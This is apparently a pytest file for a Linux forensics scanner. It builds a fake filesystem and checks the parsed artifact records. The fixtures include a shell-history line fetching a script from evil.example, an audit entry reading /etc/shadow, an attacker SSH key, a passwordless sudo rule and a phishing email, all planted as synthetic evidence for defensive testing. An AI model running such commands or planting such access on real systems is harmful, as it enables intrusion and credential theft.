import json
import sqlite3
import struct

from macdfir_sidecar.linux_artifacts import scan_linux_root


def test_linux_desktop_ai_proxy_and_foxmail_artifacts(tmp_path):
    root = tmp_path / "root"
    ai_dir = root / "home/lha/.config/deepin/deepin-ai-plugin"
    ai_dir.mkdir(parents=True)
    conn = sqlite3.connect(ai_dir / "ai.db")
    conn.execute("create table config(key text,value text)")
    conn.execute("insert into config values('provider','OpenRouter')")
    conn.execute("insert into config values('apiKey','sk-test')")
    conn.commit()
    conn.close()
    clash = root / "home/lha/.config/clash-verge"
    clash.mkdir(parents=True)
    (clash / "verge.yaml").write_text("mixed-port: 9527\n", encoding="utf-8")
    mail = root / "home/lha/.deepinwine/Foxmail/mail"
    mail.mkdir(parents=True)
    (mail / "phish.eml").write_text("From: hf13338261292@outlook.com\nTo: victim\nSubject: 钓鱼通知\n\nbody", encoding="utf-8")
    ext = root / "home/lha/.config/google-chrome/Default/Extensions/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa/1.0_0"
    ext.mkdir(parents=True)
    (ext / "manifest.json").write_text('{"manifest_version":3,"name":"Linux Ext","version":"1.0","permissions":["tabs"],"host_permissions":["<all_urls>"]}', encoding="utf-8")
    (root / "home/lha/.config/google-chrome/Default/Bookmarks").write_text('{"roots":{"bookmark_bar":{"type":"folder","name":"Bookmarks bar","children":[{"type":"url","id":"3","guid":"g1","name":"GitHub","url":"https://github.com","date_added":"13350000000000000"}]}}}', encoding="utf-8")
    (root / "home/lha/.zsh_history").write_text(': 1700000000:5;curl http://evil.example/x.sh\n: 1700000060:0;ls\n', encoding="utf-8")
    (root / "home/lha/.bash_history").write_text('#1700000100\nveracrypt secret.vc\n', encoding="utf-8")
    ssh_dir = root / "home/lha/.ssh"; ssh_dir.mkdir(parents=True)
    (ssh_dir / "authorized_keys").write_text('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDA attacker@host\n', encoding="utf-8")
    (ssh_dir / "config").write_text('Host evil\n  HostName 10.0.0.8\n  IdentityFile ~/.ssh/id_ed25519\n', encoding="utf-8")
    fish_dir = root / "home/lha/.local/share/fish"; fish_dir.mkdir(parents=True)
    (fish_dir / "fish_history").write_text('- cmd: kubectl delete pod x\n  when: 1700000120\n', encoding="utf-8")
    leveldb_dir = root / "home/lha/.config/discord/Session Storage"; leveldb_dir.mkdir(parents=True)
    (leveldb_dir / "CURRENT").write_text("MANIFEST-000001\n", encoding="utf-8")
    (leveldb_dir / "LOCK").write_bytes(b"")
    entries=[
        (b"namespace-abcdef-https://discord.com",b"1"),
        (b"map-1-token",b"1"),
        (b"map-1-flag","flag{leveldb}".encode("utf-16-le")),
    ]
    payload=b"".join(b"\x01"+bytes([len(key)])+key+bytes([len(value)])+value for key,value in entries)
    batch=struct.pack("<QI",1,len(entries))+payload
    (leveldb_dir / "000001.log").write_bytes(struct.pack("<IHB",0,len(batch),1)+batch)
    docker_dir = root / "var/lib/docker/containers/abc123"; docker_dir.mkdir(parents=True)
    (docker_dir / "abc123-json.log").write_text('{"log":"flag{docker-log}\\n","stream":"stdout","time":"2023-11-14T22:13:20Z"}\n', encoding="utf-8")
    etc_dir = root / "etc"; etc_dir.mkdir(parents=True)
    (etc_dir / "passwd").write_text('root:x:0:0:root:/root:/bin/bash\n', encoding="utf-8")
    (etc_dir / "shadow").write_text('alice:$6$rounds=5000$saltsalt$abcdef:19600:0:99999:7:::\n', encoding="utf-8")
    (etc_dir / "sudoers").write_text('alice ALL=(ALL) NOPASSWD: /bin/bash\n', encoding="utf-8")
    (root / ".env").write_text('DB_PASSWORD=supersecret123\n', encoding="utf-8")
    apt_dir = root / "var/log/apt"; apt_dir.mkdir(parents=True)
    (apt_dir / "history.log").write_text('Start-Date: 2023-11-14  22:13:20\nCommandline: apt install evilpkg\nInstall: evilpkg:amd64 (1.0, automatic)\nEnd-Date: 2023-11-14  22:13:30\n\n', encoding="utf-8")
    dpkg_dir = root / "var/lib/dpkg"; dpkg_dir.mkdir(parents=True)
    (dpkg_dir / "status").write_text('Package: evilpkg\nStatus: install ok installed\nVersion: 1.0\nArchitecture: amd64\nDescription: test package\n\n', encoding="utf-8")
    audit_dir = root / "var/log/audit"; audit_dir.mkdir(parents=True)
    (audit_dir / "audit.log").write_text('type=EXECVE msg=audit(1700000000.123:456): argc=3 a0="bash" a1="-c" a2=6563686f20666c6167\n', encoding="utf-8")
    import gzip
    (audit_dir / "audit.log.1.gz").write_bytes(gzip.compress(b'type=EXECVE msg=audit(1700000060.123:457): argc=2 a0="cat" a1=2f6574632f736861646f77\n'))
    utmp_fmt="<h2xi32s4s32s256shhiii4i20s"
    rec=struct.pack(utmp_fmt,7,1234,b"pts/0",b"tty0",b"alice",b"10.0.0.8",0,0,99,1700000000,0,0,0,0,0,b"")
    (root / "var/log/wtmp").write_bytes(rec)
    (root / "var/log/lastlog").write_bytes(struct.pack("<q32s256s",1700000000,b"pts/1",b"192.0.2.9"))
    journal_dir = root / "var/log/journal/test"; journal_dir.mkdir(parents=True)
    (journal_dir / "system.journal").write_bytes(b"not-a-real-journal")
    conn = sqlite3.connect(root / "home/lha/.config/google-chrome/Default/History")
    conn.execute("create table urls(id integer,url text,title text,visit_count integer,typed_count integer,last_visit_time integer,hidden integer)")
    conn.execute("insert into urls values(1,?,?,?,0,13350000000000000,0)",("https://example.com","Example",2))
    conn.commit();conn.close()

    output = tmp_path / "out"
    summary = scan_linux_root(root, output)
    assert summary["linux_desktop_apps"] >= 5
    rows = [json.loads(line) for line in (output / "linux_desktop_apps.jsonl").read_text().splitlines() if line.strip()]
    assert any(row.get("record_type") == "linux_proxy_config" and row.get("value") == "9527" for row in rows)
    assert any(row.get("record_type") == "linux_email_message" and row.get("from") == "hf13338261292@outlook.com" and row.get("phishing_hint") for row in rows)
    sqlite_rows = [row for row in rows if row.get("record_type") == "linux_desktop_sqlite_record"]
    assert any(row.get("interesting_values", {}).get("value") == "OpenRouter" for row in sqlite_rows)
    assert any(row.get("interesting_values", {}).get("value") == "sk-test" and row.get("ai_config_hint") for row in sqlite_rows)
    extension_rows = [json.loads(line) for line in (output / "linux_browser_extensions.jsonl").read_text().splitlines() if line.strip()]
    assert extension_rows and extension_rows[0]["name"] == "Linux Ext"
    assert "broad-or-sensitive-permission:<all_urls>" in extension_rows[0]["risk_indicators"] 
    bookmark_rows = [json.loads(line) for line in (output / "linux_browser_bookmarks.jsonl").read_text().splitlines() if line.strip()]
    bookmark = next(row for row in bookmark_rows if row.get("record_type") == "chromium_bookmark")
    assert bookmark["name"] == "GitHub"
    assert bookmark["date_added_utc"] == "2024-01-17T21:20:00+00:00" 
    browser_rows=[json.loads(line) for line in (output / "linux_browser_sqlite.jsonl").read_text().splitlines() if line.strip()]
    history=next(row for row in browser_rows if row.get("record_type")=="mobile_browser_history")
    assert history["url"]=="https://example.com"
    assert history["linux_browser_source"].endswith("Default/History") 
    config_rows=[json.loads(line) for line in (output / "linux_config_rows.jsonl").read_text().splitlines() if line.strip()]
    shell_rows=[row for row in config_rows if row.get("config_type")=="shell_history"]
    assert any(row.get("command")=="curl http://evil.example/x.sh" and row.get("timestamp_utc")=="2023-11-14T22:13:20+00:00" for row in shell_rows)
    assert any(row.get("command")=="veracrypt secret.vc" and row.get("timestamp_utc")=="2023-11-14T22:15:00+00:00" for row in shell_rows) 
    assert any(row.get("command")=="kubectl delete pod x" and row.get("timestamp_utc")=="2023-11-14T22:15:20+00:00" for row in shell_rows) 
    journal_rows=[json.loads(line) for line in (output / "linux_journal.jsonl").read_text().splitlines() if line.strip()]
    assert journal_rows and journal_rows[0]["record_type"]=="systemd_journal_error" 
    audit_rows=[json.loads(line) for line in (output / "linux_audit.jsonl").read_text().splitlines() if line.strip()]
    audit_row=next(row for row in audit_rows if row.get("audit_type")=="EXECVE")
    assert audit_row["serial"]=="456" and audit_row["timestamp_utc"]=="2023-11-14T22:13:20+00:00"
    assert audit_row["command"]=="bash -c echo flag" 
    ssh_rows=[json.loads(line) for line in (output / "linux_ssh.jsonl").read_text().splitlines() if line.strip()]
    assert any(row.get("record_type")=="ssh_authorized_key" and row.get("comment")=="attacker@host" and row.get("fingerprint_sha256","").startswith("SHA256:") for row in ssh_rows)
    assert any(row.get("record_type")=="ssh_client_config" and row.get("host")=="evil" and row.get("directive")=="identityfile" for row in ssh_rows) 
    package_rows=[json.loads(line) for line in (output / "linux_packages.jsonl").read_text().splitlines() if line.strip()]
    assert any(row.get("record_type")=="dpkg_installed_package" and row.get("package")=="evilpkg" and row.get("version")=="1.0" for row in package_rows)
    assert any(row.get("record_type")=="apt_transaction" and row.get("action")=="install" and row.get("package_count")>=1 and "apt install evilpkg"==row.get("commandline") for row in package_rows) 
    login_rows=[json.loads(line) for line in (output / "linux_logins.jsonl").read_text().splitlines() if line.strip()]
    login=next(row for row in login_rows if row.get("record_type")=="linux_utmp_record")
    assert login["user"]=="alice" and login["host"]=="10.0.0.8" and login["timestamp_utc"]=="2023-11-14T22:13:20+00:00" 
    account_rows=[json.loads(line) for line in (output / "linux_accounts.jsonl").read_text().splitlines() if line.strip()]
    shadow=next(row for row in account_rows if row.get("type")=="shadow_user")
    assert shadow["name"]=="alice" and shadow["password_hash_algorithm"]=="sha512crypt" and "abcdef" not in json.dumps(shadow)
    assert any(row.get("type")=="sudoers_rule" and row.get("nopasswd") is True for row in account_rows) 
    container_rows=[json.loads(line) for line in (output / "linux_containers.jsonl").read_text().splitlines() if line.strip()]
    assert any(row.get("record_type")=="docker_container_log" and "flag{docker-log}" in row.get("log","") for row in container_rows) 
    env_row=next(row for row in config_rows if row.get("config_type")=="application_config")
    assert "supersecret123" not in json.dumps(env_row) and env_row.get("secret_redacted") is True and env_row.get("secret_length")==14 
    leveldb_rows=[json.loads(line) for line in (output / "linux_leveldb_inventory.jsonl").read_text().splitlines() if line.strip()]
    assert leveldb_rows and leveldb_rows[0]["application_hint"]=="discord" and leveldb_rows[0]["storage_context"]=="session_storage" 
    leveldb_record_rows=[json.loads(line) for line in (output / "linux_leveldb_records.jsonl").read_text().splitlines() if line.strip()] if (output / "linux_leveldb_records.jsonl").exists() else []
    assert any("flag{leveldb}" in str(row) for row in leveldb_record_rows) 
    assert any(row.get("record_type")=="linux_lastlog_record" and row.get("user")=="root" and row.get("host")=="192.0.2.9" for row in login_rows) 
    assert any(row.get("serial")=="457" and row.get("command")=="cat /etc/shadow" for row in audit_rows)
